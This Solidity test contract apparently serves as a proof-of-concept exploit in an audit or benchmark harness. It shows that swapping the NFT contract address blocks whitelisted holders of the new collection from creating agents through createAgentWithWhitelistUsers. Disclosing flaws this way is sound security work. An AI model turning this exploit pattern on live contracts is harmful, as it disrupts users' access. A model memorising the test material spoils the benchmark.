// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L01_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 oldNFT = new MockERC721();
        MockERC721 newNFT = new MockERC721();
        address alice = address(0xA11CE1);
        address carol = address(0xCA201);
        address bob = address(0xB0B);

        _attacker(alice);
        _setup(oldNFT, newNFT, alice, carol, bob);

        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            bytes32(uint256(1)), "proposal", address(0), "url", uint256(5)
        );
        vm.startPrank(carol);
        bool okBefore = _probe("whitelistCreateAgent", address(blueprint), dataBefore);
        vm.stopPrank();
        assertTrue(okBefore, "before probe failed");

        vm.startPrank(alice);
        blueprint.createAgentWithWhitelistUsers(bytes32(uint256(2)), "proposal", address(0), "url", 4);
        vm.stopPrank();

        blueprint.setNFTContractAddress(address(newNFT));

        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            bytes32(uint256(3)), "proposal", address(0), "url", uint256(4)
        );
        vm.startPrank(bob);
        bool okAfter = _probe("whitelistCreateAgent", address(blueprint), dataAfter);
        vm.stopPrank();
        assertFalse(okAfter, "after probe should revert");
    }

    function _setup(MockERC721 oldNFT, MockERC721 newNFT, address alice, address carol, address bob) private {
        blueprint.setNFTContractAddress(address(oldNFT));
        oldNFT.mint(alice, 4);
        oldNFT.mint(carol, 5);
        newNFT.mint(bob, 4);
        blueprint.addWhitelistAddress(alice);
        blueprint.addWhitelistAddress(carol);
        blueprint.addWhitelistAddress(bob);
    }
}
